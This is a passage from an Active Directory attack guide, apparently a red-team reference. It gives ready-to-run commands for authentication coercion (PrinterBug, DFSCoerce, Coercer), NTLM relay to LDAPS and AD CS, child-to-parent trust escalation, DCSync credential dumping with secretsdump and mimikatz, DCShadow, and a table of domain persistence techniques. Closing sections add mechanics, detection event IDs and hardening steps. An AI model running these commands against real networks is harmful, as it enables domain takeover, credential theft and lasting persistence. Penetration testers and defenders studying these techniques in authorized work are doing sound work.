python3 printerbug.py 'corp.local/user:pass' <TARGET_IP> <ATTACKER_LISTENER_IP>
python3 dfscoerce.py -u user -p pass <ATTACKER_LISTENER_IP> <TARGET_IP>
python3 shadowcoerce.py -u user -p pass <ATTACKER_LISTENER_IP> <TARGET_IP>
# Coercer automates multiple triggers/protocols
coercer coerce -u user -p pass -d corp.local -t <TARGET_IP> -l <ATTACKER_IP> --filter-method-name EfsRpc*
```

**Prerequisites:** patch level; relevant service/protocol available (Print Spooler, EFSRPC, DFS, etc.); network reachability; credentials if required. Coercion alone triggers authentication; chain with:
- **Unconstrained delegation host** to capture DC machine TGT, or
- **NTLM relay** to LDAP/LDAPS/SMB/ADCS to perform ACL/ADCS attacks.

### NTLM Relay Chains

```bash
# Prepare target list (e.g., unsigned SMB hosts) and disable poisoning in Responder.conf
nxc smb <SUBNET> --gen-relay-list relay_targets.txt
# Run poisoner + relay together only when configured to avoid port conflicts
impacket-ntlmrelayx -tf relay_targets.txt -smb2support
# Relay to LDAPS to add a computer, shadow credential, RBCD, or ACL change
impacket-ntlmrelayx -t ldaps://<DC_IP> --add-computer 'RELAYPC$' 'RelayPass123!'
impacket-ntlmrelayx -t ldaps://<DC_IP> --shadow-credentials --shadow-target '<TARGET$>'
impacket-ntlmrelayx -t ldaps://<DC_IP> --escalate-user '<ATTACKER_USER>'
# Relay to ADCS web enrollment
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp --adcs --template DomainController
```

**Signing/EPA defenses:** SMB signing required breaks SMB relay; LDAP signing + channel binding / EPA breaks LDAP relay; ADCS HTTPS + EPA breaks ESC8; NTLM disabled/restricted breaks relay entirely. `MS08-068` prevents same-host reflection; relay is cross-host and requires the relayed account to have rights on destination. `mitm6`/DHCPv6 provides IPv6 DNS takeover on networks lacking IPv6 security controls.

### Notable AD CVEs & Boundaries

- **Zerologon (CVE-2020-1472):** Netlogon cryptographic flaw allowing domain controller machine account takeover; patched. Exploitation resets machine password and can break replication/trusts; not for production without extreme care. Detection: Netlogon/event 5827/5828/5829, unusual `NetrServerAuthenticate`.
- **noPac (CVE-2021-42278 + CVE-2021-42287):** `sAMAccountName` spoofing combined with KDC PAC confusion; obtain Domain Admin ticket; patched. Tools like `noPac.py`/`Pachine`; noisy and patch-dependent.
- **PrintNightmare (CVE-2021-34527):** Spooler RPC arbitrary DLL loading; can lead to SYSTEM/DC compromise; patched; disabling Spooler mitigates.
- **Certifried (CVE-2022-26923):** Machine account certificate impersonation via `dNSHostName`/`servicePrincipalName` mismatch; patched May 2022; strong cert mapping.
- **Bronze Bit (CVE-2020-17049):** Kerberos delegation forwarding behavior bypass; patched. `getST -force-forwardable` in lab.
- **PetitPotam/PrinterBug/etc.:** Coercion techniques, not direct RCE; impact via relay/delegation/ADCS.

**Rule:** verify exact OS build/patch, service availability (Spooler/Netlogon/ADCS), and target impact. Prefer non-destructive ACL/credential paths; test on lab snapshots; avoid actions that reset machine passwords or modify CA/template configs without cleanup plan.

---

## 11. Trusts, DCSync, DCShadow & Domain Persistence

### Trusts & Child-to-Parent Escalation

```powershell
Get-ADTrust -Filter * -Properties * | Format-List Name,Direction,ForestTransitive,SIDFilteringQuarantined,SelectiveAuthentication,TdoDomainSid,TrustAttributes,SecurityIdentifier
Get-DomainTrust -Domain child.corp.local
Get-DomainTrustMapping
nltest /domain_trusts /all_trusts
```

- **Parent-child (same forest):** child `krbtgt` compromise + parent domain SID lets you forge ExtraSids Golden Tickets for Enterprise Admins (`-519`) / Schema Admins (`-518`), bypassing standard trust boundary because intra-forest trusts are transitive/two-way and SID filtering is typically not applied between parent/child. Patch? No—this is Kerberos trust design; mitigate by krbtgt rotation, tiering, forest segmentation, and reducing child Domain Admin risk.
- **Cross-forest/external trust:** direction, SID filtering (`SIDFilteringQuarantined`), selective authentication determine whether SIDs from other forest are honored; cross-trust ACLs, shared accounts/groups, and MSSQL links may still bridge.
- **Trust key extraction:** Mimikatz `lsadump::trust /patch` or `lsadump::dcsync /domain:... /user:trust$`? Trust TDO `trustAuthIncoming/Outgoing` can forge inter-realm tickets (`ticketer` with trust key); requires high privilege (DC/DA) and careful understanding of direction.

```bash
# Impacket cross-trust helpers (authorized lab)
impacket-raiseChild corp.local/user:pass -target-exec <PARENT_DC_IP>
impacket-goldenPac parent.corp.local/user:pass@dc.parent.corp.local
```

### DCSync, DCShadow & Replication

```bash
# DCSync specific/all
impacket-secretsdump -just-dc 'corp.local/user:pass'@<DC_IP>
impacket-secretsdump -just-dc-user krbtgt 'corp.local/user:pass'@<DC_IP>
impacket-secretsdump -just-dc-ntlm 'corp.local/user:pass'@<DC_IP>
```

```cmd
mimikatz.exe "lsadump::dcsync /domain:corp.local /user:krbtgt" exit
:: DCShadow (requires privileged context and a second DC + replication/adm levels)
mimikatz.exe "lsadump::dcshadow /object:CN=user,CN=Users,DC=corp,DC=local /attribute:..." exit
mimikatz.exe "lsadump::dcshadow /push" exit
```

`DCShadow` temporarily registers a rogue DC via replication RPCs and pushes attribute changes, typically requiring Domain Admin/Schema Admin/Enterprise Admin-level rights on multiple DCs and advanced environment conditions. Modern detections include unusual replication connections, `DRSUAPI`/`DCSync` events, `4928`/`4929` directory replication events and `4662`. Do not attempt without explicit scope, high privilege, and cleanup plan.

### AD Persistence (Beyond Host Persistence)

| Technique | Summary | Detection / Mitigation |
|---|---|---|
| Golden/Silver/Diamond tickets | Forged tickets using krbtgt/service keys | Rotate krbtgt twice, protect keys, anomalous ticket lifetimes/encryption, monitor TGT issuance |
| DCSync rights | ACEs granting replication rights to user/group on domain root | Audit domain DACLs; 4662; restrict replication rights |
| AdminSDHolder / SDProp | Modify `AdminSDHolder` ACL to inherit onto protected admin accounts every 60 min | Monitor didirectory changes (`5136`), audit AdminSDHolder ACL |
| SIDHistory injection | Add privileged SID to `sIDHistory` on account | Monitor `sIDHistory` changes; SID filtering across trusts |
| Shadow Credentials on privileged account | Add `msDS-KeyCredentialLink` key for cert/passwordless auth | 5136 on attribute; audit key credentials |
| RBCD persistence | Set `msDS-AllowedToActOnBehalfOfOtherIdentity` on high-value computer | Monitor attribute writes; restrict ACLs/MachineAccountQuota |
| ADCS certificate persistence | Long-lived cert/template abuse or CA key compromise | Monitor enrollment/template/CA changes, retire rogue certs, protect CA keys |
| GPO persistence | Startup script/Scheduled task/immediate task via GPO | Monitor GPO edits/links, SYSVOL scripts, `SharpGPOAbuse` artifacts |
| ACL backdoors | Grant `WriteDacl`/`GenericAll`/DCSync to controlled principal | Periodic ACL baseline/diffing; alert 5136; cleanup |
| DSRM password | Local DSRM admin password on DC (used for recovery) | Extract via `lsadump::sam` on DC; restrict DC admin, rotate DSRM, monitor |
| krbtgt keys/trust keys | Long-term domain/trust persistence | Regular krbtgt rotation (twice) and trust password rotation after compromise |
| gMSA/LAPS read persistence | Rights to read managed passwords | Monitor attribute access/delegation; use Windows LAPS auditing |
| Golden SAML (AD FS) | Signing certificate/token-signing key theft allows forged SAML tokens | Protect AD FS signing certs/HSM, monitor token issuance, rotate after compromise |
| Azure AD Connect / Sync account | `MSOL_*` account/ADSync DB often contains privileged directory creds | Tier-0 protection, restrict server access, monitor ADSync DB/credentials |

**Cleanup:** every ACL, key credential, RBCD attribute, GPO link, template modification, CA setting, cache/session, and created account/computer must be logged and reversed. Prefer non-persistent objectives for standard red team scope; persistence only if explicitly requested in RoE.

---

## 12. AD Attack Lab & Reporting Checklist

1. Build an AD lab with multiple domains/forest trust if possible; include ADCS, Exchange-like service accounts, LAPS/gMSA, and vulnerable ACL/delegation settings.
2. Practice the full chain: unauthenticated enum → low-priv user → Kerberoast/AS-REP → ACL/shadow credentials → ADCS → DCSync → Golden Ticket → child-to-parent ExtraSids.
3. For each attack, record preconditions, exact commands, cleanup, generated telemetry, and defensive control that would break it.
4. Verify certificate attacks with current `certipy find` ESC output and patch-level context (strong mapping, security extension).
5. Produce a chain diagram with BloodHound edges, impact, evidence, and prioritized remediations (tiering, ADCS hardening, signing, delegation cleanup, krbtgt rotation, ACL hygiene).

---

## 13. Mechanics, Limits & Defensive Telemetry

### Poisoning and Relay Prerequisites
LLMNR/NBT-NS/mDNS poisoning depends on name-resolution fallback being enabled and a victim sending a lookup for a name the attacker can answer on the same broadcast/multicast domain; switched/segmented networks, disabled protocols, or client-side DNS suffixes reduce exposure. Captured Net-NTLMv2 is an offline-crackable response, not a reusable hash for pass-the-hash; success depends on the password strength and challenge/response details. If NTLM is disabled or outbound SMB is blocked, poisoning may be ineffective.

NTLM relay requires the attacker to redirect/coerce an authentication exchange to a destination that accepts NTLM and does not enforce an integrity channel (SMB signing required, LDAP signing + channel binding/EPA, AD CS EPA, etc.). The relayed identity's privileges decide impact: relaying a domain user to LDAP could allow ACL/Shadow Credentials changes only if the user has rights or the relay tool can exploit a misconfiguration; relaying a machine account or admin may yield more. Same-host reflection was mitigated long ago (MS08-068), but cross-host relay and coerce-and-relay chains remain common. SMB signing defaults vary by Windows version/SKU and must be verified, not assumed.

### Password Spraying Safety
Lockout thresholds can be enforced by domain policy or fine-grained password policies on specific users/groups; existing bad-password counts, observation windows, and Kerberos/NTLM failure counters matter. A spray pattern that tries one password per user and waits may still lock accounts if previous attempts were made or if policy differs by OU/group. Check `--pass-pol` where possible, understand the organization's policy, use low-volume attempts and stop-on-success, and monitor for lockouts. Kerberos spraying can avoid some SMB/4625 paths but still produces DC events (`4771`/`4768` patterns) and is not invisibility.

### ACL and Shadow Credentials Mechanics
- **ACL rights are not all equal:** `GenericAll` includes many standard rights; `WriteDacl` lets you modify the object's DACL (subject to ownership/security descriptors), `WriteOwner` lets you take ownership then change the DACL, and `ForceChangePassword` is an extended right (`User-Force-Change-Password`). Some operations require account flags/constraints (e.g., target not protected, password policy, or specific attribute permissions). Verify the effective right on the object, not just a BloodHound edge, because inheritance and deny ACEs matter.
- **Shadow Credentials (`msDS-KeyCredentialLink`):** Requires write permission on that attribute (often via `GenericWrite`/`GenericAll`) and a KDC/domain supporting PKINIT/Windows Hello for Business key credentials. The attacker generates a key pair/certificate, writes the key credential blob, then authenticates with PKINIT; this creates a TGT and may return the NT hash via UnPAC-the-Hash depending on KDC/account configuration. Cleanup/removal of the credential link is required to restore state, and the modification itself is auditable (`5136` directory service changes when auditing is enabled).
- **Privilege escalation via domain root:** Modifying domain-root ACLs to grant replication rights (`DS-Replication-Get-Changes`/`-All`) enables DCSync. `GenericAll`/`WriteDacl` on the domain object can permit such ACL modification if the attacker can write the DACL; this is a Tier-0 change and should be alerted.

### Delegation Mechanics and Caveats
- **Unconstrained delegation:** A computer/user account with `TRUSTED_FOR_DELEGATION` can receive a forwardable TGT from any authenticating user and impersonate them to other services. Coercing a DC to authenticate to such a host (PetitPotam/PrinterBug) can yield a DC machine TGT, enabling DCSync. Protections: mark sensitive accounts "Account is sensitive and cannot be delegated", add to Protected Users, remove unconstrained delegation, disable Print Spooler/coercion surfaces where possible.
- **Constrained delegation (KCD):** `msDS-AllowedToDelegateTo` lists allowed target SPNs; `S4U2Self` + `S4U2Proxy` allows impersonation when permitted (with or without protocol transition depending on `TRUSTED_TO_AUTH_FOR_DELEGATION`). KCD does not give access to arbitrary services beyond the configured SPNs, but those SPNs can be high impact.
- **Resource-based constrained delegation (RBCD):** Controlled by the target resource's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute, so an attacker with write access to a computer object can configure delegation from a controlled account (e.g., created machine account if `ms-DS-MachineAccountQuota > 0`) and obtain service tickets as arbitrary users. `S4U2Self` issues a ticket for the controlled service account without requiring `TRUSTED_TO_AUTH_FOR_DELEGATION`, and the KDC then checks the target's RBCD attribute for `S4U2Proxy`. Mitigations: set `ms-DS-MachineAccountQuota = 0`, restrict who can write computer object attributes, protect privileged accounts, and monitor attribute changes.
- **Ticket forgery:** Golden Tickets require the domain `krbtgt` key and can forge TGTs/PACs; Silver Tickets require the target service account key and only grant access to that service. `krbtgt` password rotation (twice to invalidate existing tickets) and monitoring anomalous ticket lifetimes/encryption types help, though forged tickets may look valid until keys rotate.

### Coercion and AD CS
- **Coercion protocols** (PetitPotam/MS-EFSRPC, PrinterBug/MS-RPRN, and variants) cause a target to authenticate to an attacker-controlled SMB/HTTP endpoint. Success depends on patch level, service availability, and authentication/coercion hardening (RPC restrictions, disabling spooler, patching). Coercion alone yields authentication, not code execution; chaining with relay or unconstrained delegation is what creates compromise.
- **AD CS ESC families:** Certificate template and CA misconfigurations permit enrollment as privileged principals, client authentication with weak mapping, relay to web enrollment, or CA takeover. `certipy-ad find -vulnerable` enumerates known ESC patterns, but the categories evolve (ESC1–ESC13 and beyond) and each has specific prerequisites (template permissions, EKU, SAN flags, `msPKI-Certificate-Name-Flag`, enrollment agent rights, `EDITF_ATTRIBUTESUBJECTALTNAME2`, CA ACLs). Issued certificates are credentials: revocation, template fixes, CA hardening, EPA, and monitoring issuance (`4886`/`4887`) are key.
- **DCSync and trusts:** DCSync requires replication rights and network access to a DC; it does not by itself give code execution or passwords for every account, and `krbtgt` key extraction enables Golden Tickets. Cross-forest attacks depend on trust direction, SID filtering, selective authentication, and shared identities/groups; ExtraSids works where SID filtering permits it and the attacker has the child `krbtgt` key and parent domain SID.

### Defensive Telemetry and Operational Limits
Watch for changes to ACLs, `msDS-KeyCredentialLink`, `msDS-AllowedToActOnBehalfOfOtherIdentity`, userAccountControl flags, GPO links, SPNs, and trust attributes; enable auditing on directory service changes (`5136`, `5137`, `4662`). Network/identity telemetry: Responder-like poisoning responses, NTLM relay to LDAP/SMB/HTTP, unusual authentication from machine accounts, Kerberos ticket anomalies, AD CS enrollment bursts, and outbound SMB coercion from DCs/servers. Limits: many attacks use legitimate protocols and credentials, so detection requires baselining normal administrative patterns. All exploitation must be authorized and scoped; coercing DCs or modifying ACLs can disrupt production and requires careful cleanup/reporting.

---

## 14. Defensive Detection, Hardening & References

- Disable **LLMNR**, **NBT-NS**, and **WPAD** via GPO.
- **Require SMB Signing**, **LDAP Signing + Channel Binding**, and **AD CS EPA** across all domain hosts.
- Set **`ms-DS-MachineAccountQuota = 0`** and disable Print Spooler on Domain Controllers.
- Monitor **Event ID `4662`** (replication GUIDs `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` / `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`) for `DCSync`, **`4769`** (`0x17` RC4) for Kerberoasting, and **`4886`/`4887`** for suspicious AD CS certificate issuance.
- Protect Tier-0 accounts (Protected Users / sensitive-account flags), restrict ACL changes, rotate `krbtgt` after suspected compromise, and monitor Shadow Credentials/RBCD attribute modifications (`5136`).

- SpecterOps — [Certified Pre-Owned: Abusing AD CS](https://posts.specterops.io/certified-pre-owned-d95910965cd2)
- Certipy — [Official GitHub Documentation](https://github.com/ly4k/Certipy)
- Microsoft Learn — [Protected Users Security Group](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- MITRE ATT&CK — [T1003.006: DCSync](https://attack.mitre.org/techniques/T1003/006/), [T1557.001: LLMNR/NBT-NS Poisoning](https://attack.mitre.org/techniques/T1557/001/), [T1649: AD CS Abuse](https://attack.mitre.org/techniques/T1649/)
